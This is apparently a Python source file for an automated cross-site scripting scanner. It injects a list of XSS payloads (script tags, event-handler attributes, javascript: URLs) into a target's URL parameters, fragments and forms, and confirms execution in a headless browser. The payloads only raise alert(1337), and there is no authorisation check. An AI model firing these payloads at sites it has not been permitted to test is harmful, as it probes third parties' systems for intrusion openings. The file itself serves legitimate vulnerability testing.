import time
import re
from urllib.parse import urlparse, parse_qs, urlencode, urlunparse
from playwright.sync_api import sync_playwright
import requests
import logging

logger = logging.getLogger(__name__)

XSS_PAYLOADS = {
    'html': [
        '<script>alert(1337)</script>',
        '<img src=x onerror=alert(1337)>',
        '<svg onload=alert(1337)>',
        '<iframe src="javascript:alert(1337)">',
        '<body onload=alert(1337)>',
        '<details open ontoggle=alert(1337)>',
    ],
    'attribute': [
        '" onmouseover="alert(1337)"',
        '\' onmouseover=\'alert(1337)\'',
        '" autofocus onfocus="alert(1337)"',
        '\' autofocus onfocus=\'alert(1337)\'',
        '"><script>alert(1337)</script>',
        '\'>\'><script>alert(1337)</script>',
    ],
    'javascript': [
        '\';alert(1337);//',
        '\";alert(1337);//',
        '});alert(1337);//',
        '\'-alert(1337)-\'',
        '${alert(1337)}',
    ],
    'url': [
        'javascript:alert(1337)',
        'data:text/html,<script>alert(1337)</script>',
        'javascript:void(alert(1337))',
    ]
}

CANARY = 'XSSTEST1337'

def detect_context(html_content, param_value):
    """Detect where the parameter appears in the HTML"""
    contexts = []
    
    if re.search(f'<[^>]*{re.escape(param_value)}[^>]*>', html_content):
        contexts.append('html')
    
    if re.search(f'["\'][^"\']*{re.escape(param_value)}[^"\']*["\']', html_content):
        contexts.append('attribute')
    
    if re.search(f'<script[^>]*>.*{re.escape(param_value)}.*</script>', html_content, re.DOTALL | re.IGNORECASE):
        contexts.append('javascript')
    
    if re.search(f'(href|src)=["\'][^"\']*{re.escape(param_value)}', html_content, re.IGNORECASE):
        contexts.append('url')
    
    if not contexts:
        contexts.append('html')
    
    return list(set(contexts))

def test_reflected_xss(target_url, session):
    """Test for reflected XSS in URL parameters"""
    vulnerabilities = []
    
    parsed = urlparse(target_url)
    params = parse_qs(parsed.query)
    
    if not params:
        logger.info("[XSS Scanner] No URL parameters found, checking for input fields...")
        return vulnerabilities
    
    logger.info(f"[XSS Scanner] Testing {len(params)} URL parameter(s) for reflected XSS")
    
    for param_name, param_values in params.items():
        logger.info(f"[XSS Scanner] Testing parameter: {param_name}")
        
        test_params = params.copy()
        test_params[param_name] = [CANARY]
        
        test_query = urlencode({k: v[0] for k, v in test_params.items()})
        test_url = urlunparse((parsed.scheme, parsed.netloc, parsed.path, '', test_query, ''))
        
        try:
            response = requests.get(test_url, timeout=10, verify=False)
            html = response.text
            
            if CANARY not in html:
                logger.info(f"[XSS Scanner] Parameter {param_name} not reflected in response")
                continue
            
            contexts = detect_context(html, CANARY)
            logger.info(f"[XSS Scanner] Parameter {param_name} reflected in contexts: {contexts}")
            
            for context in contexts:
                payloads = XSS_PAYLOADS.get(context, XSS_PAYLOADS['html'])
                
                for payload in payloads:
                    test_params[param_name] = [payload]
                    payload_query = urlencode({k: v[0] for k, v in test_params.items()})
                    payload_url = urlunparse((parsed.scheme, parsed.netloc, parsed.path, '', payload_query, ''))
                    
                    try:
                        vuln_response = requests.get(payload_url, timeout=10, verify=False)
                        
                        if payload in vuln_response.text or 'alert(1337)' in vuln_response.text:
                            if verify_xss_execution(payload_url):
                                logger.warning(f"[XSS Scanner] ⚠️ REFLECTED XSS FOUND in parameter {param_name}!")
                                vulnerabilities.append({
                                    'type': 'Reflected XSS',
                                    'severity': 'high',
                                    'parameter': param_name,
                                    'context': context,
                                    'payload': payload,
                                    'url': payload_url,
                                    'method': 'GET',
                                    'proof': f'Payload executed in {context} context'
                                })
                                break
                    except Exception as e:
                        logger.debug(f"[XSS Scanner] Error testing payload: {e}")
                        continue
                
                if vulnerabilities and vulnerabilities[-1]['parameter'] == param_name:
                    break
                    
        except Exception as e:
            logger.error(f"[XSS Scanner] Error testing parameter {param_name}: {e}")
    
    return vulnerabilities

def test_dom_xss(target_url):
    """Test for DOM-based XSS using browser automation"""
    vulnerabilities = []
    
    logger.info(f"[XSS Scanner] Testing for DOM XSS using browser automation")
    
    dom_payloads = [
        '#<img src=x onerror=alert(1337)>',
        '#"><script>alert(1337)</script>',
        '#javascript:alert(1337)',
        '?q=<img src=x onerror=alert(1337)>',
    ]
    
    try:
        with sync_playwright() as p:
            browser = p.chromium.launch(headless=True)
            context = browser.new_context(
                ignore_https_errors=True
            )
            
            for payload in dom_payloads:
                test_url = target_url + payload
                page = context.new_page()
                
                alert_triggered = False
                
                def handle_dialog(dialog):
                    nonlocal alert_triggered
                    if '1337' in dialog.message:
                        alert_triggered = True
                    dialog.dismiss()
                
                page.on('dialog', handle_dialog)
                
                try:
                    page.goto(test_url, wait_until='domcontentloaded', timeout=10000)
                    page.wait_for_timeout(2000)
                    
                    if alert_triggered:
                        logger.warning(f"[XSS Scanner] ⚠️ DOM XSS FOUND with payload: {payload}")
                        vulnerabilities.append({
                            'type': 'DOM XSS',
                            'severity': 'high',
                            'parameter': 'URL fragment/query',
                            'context': 'client-side',
                            'payload': payload,
                            'url': test_url,
                            'method': 'GET',
                            'proof': 'JavaScript alert executed in browser'
                        })
                except Exception as e:
                    logger.debug(f"[XSS Scanner] Error testing DOM payload {payload}: {e}")
                finally:
                    page.close()
            
            browser.close()
    except Exception as e:
        logger.error(f"[XSS Scanner] DOM XSS testing failed: {e}")
    
    return vulnerabilities

def verify_xss_execution(url):
    """Verify XSS payload execution using headless browser"""
    try:
        with sync_playwright() as p:
            browser = p.chromium.launch(headless=True)
            context = browser.new_context(ignore_https_errors=True)
            page = context.new_page()
            
            alert_triggered = False
            
            def handle_dialog(dialog):
                nonlocal alert_triggered
                if '1337' in dialog.message:
                    alert_triggered = True
                dialog.dismiss()
            
            page.on('dialog', handle_dialog)
            
            try:
                page.goto(url, wait_until='domcontentloaded', timeout=10000)
                page.wait_for_timeout(1500)
            except:
                pass
            
            browser.close()
            return alert_triggered
    except Exception as e:
        logger.debug(f"[XSS Scanner] Verification error: {e}")
        return False

def scan_forms(target_url):
    """Discover and test forms for XSS"""
    vulnerabilities = []
    
    logger.info(f"[XSS Scanner] Scanning forms for XSS vulnerabilities")
    
    try:
        with sync_playwright() as p:
            browser = p.chromium.launch(headless=True)
            page = browser.new_page()
            page.goto(target_url, wait_until='domcontentloaded', timeout=15000)
            
            forms = page.evaluate("""
                () => {
                    const forms = [];
                    document.querySelectorAll('form').forEach(form => {
                        const inputs = [];
                        form.querySelectorAll('input, textarea').forEach(input => {
                            if (input.type !== 'submit' && input.type !== 'button') {
                                inputs.push({
                                    name: input.name || input.id,
                                    type: input.type
                                });
                            }
                        });
                        
                        if (inputs.length > 0) {
                            forms.push({
                                action: form.action || window.location.href,
                                method: form.method || 'get',
                                inputs: inputs
                            });
                        }
                    });
                    return forms;
                }
            """)
            
            logger.info(f"[XSS Scanner] Found {len(forms)} form(s) with input fields")
            
            for form_idx, form in enumerate(forms):
                logger.info(f"[XSS Scanner] Testing form {form_idx + 1}/{len(forms)}")
                
                for input_field in form['inputs']:
                    payload = '<img src=x onerror=alert(1337)>'
                    
                    page.goto(target_url, wait_until='domcontentloaded', timeout=10000)
                    
                    alert_triggered = False
                    
                    def handle_dialog(dialog):
                        nonlocal alert_triggered
                        if '1337' in dialog.message:
                            alert_triggered = True
                        dialog.dismiss()
                    
                    page.on('dialog', handle_dialog)
                    
                    try:
                        if input_field['name']:
                            selector = f'[name="{input_field["name"]}"]'
                            page.fill(selector, payload)
                            
                            page.evaluate('document.querySelector("form").submit()')
                            page.wait_for_timeout(2000)
                            
                            if alert_triggered:
                                logger.warning(f"[XSS Scanner] ⚠️ FORM XSS FOUND in field {input_field['name']}!")
                                vulnerabilities.append({
                                    'type': 'Form-based XSS',
                                    'severity': 'high',
                                    'parameter': input_field['name'],
                                    'context': 'form input',
                                    'payload': payload,
                                    'url': form['action'],
                                    'method': form['method'].upper(),
                                    'proof': 'Payload executed after form submission'
                                })
                    except Exception as e:
                        logger.debug(f"[XSS Scanner] Error testing form field: {e}")
            
            browser.close()
    except Exception as e:
        logger.error(f"[XSS Scanner] Form scanning failed: {e}")
    
    return vulnerabilities

def run_scan(target_url, ip_address):
    """Main XSS scanning function"""
    start_time = time.time()
    
    if not target_url.startswith(('http://', 'https://')):
        target_url = f'https://{target_url}'
    
    logger.info(f"[XSS Scanner] Starting comprehensive XSS scan on {target_url}")
    
    all_vulnerabilities = []
    
    session = requests.Session()
    session.headers.update({
        'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36',
        'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8',
        'Accept-Language': 'en-US,en;q=0.9',
    })
    
    logger.info("[XSS Scanner] Phase 1: Testing reflected XSS in URL parameters")
    reflected_vulns = test_reflected_xss(target_url, session)
    all_vulnerabilities.extend(reflected_vulns)
    
    logger.info("[XSS Scanner] Phase 2: Testing DOM-based XSS")
    dom_vulns = test_dom_xss(target_url)
    all_vulnerabilities.extend(dom_vulns)
    
    logger.info("[XSS Scanner] Phase 3: Testing form-based XSS")
    form_vulns = scan_forms(target_url)
    all_vulnerabilities.extend(form_vulns)
    
    duration = f"{time.time() - start_time:.2f}s"
    
    severity_counts = {'high': 0, 'medium': 0, 'low': 0}
    type_counts = {}
    
    for vuln in all_vulnerabilities:
        severity_counts[vuln['severity']] = severity_counts.get(vuln['severity'], 0) + 1
        type_counts[vuln['type']] = type_counts.get(vuln['type'], 0) + 1
    
    logger.info(f"[XSS Scanner] Scan completed in {duration}")
    logger.info(f"[XSS Scanner] Found {len(all_vulnerabilities)} XSS vulnerabilit{'y' if len(all_vulnerabilities)==1 else 'ies'}")
    
    if all_vulnerabilities:
        logger.warning(f"[XSS Scanner] ⚠️ CRITICAL: XSS vulnerabilities detected!")
    
    return {
        'target': target_url,
        'vulnerabilities': all_vulnerabilities,
        'summary': {
            'total_found': len(all_vulnerabilities),
            'by_severity': severity_counts,
            'by_type': type_counts,
            'duration': duration
        }
    }

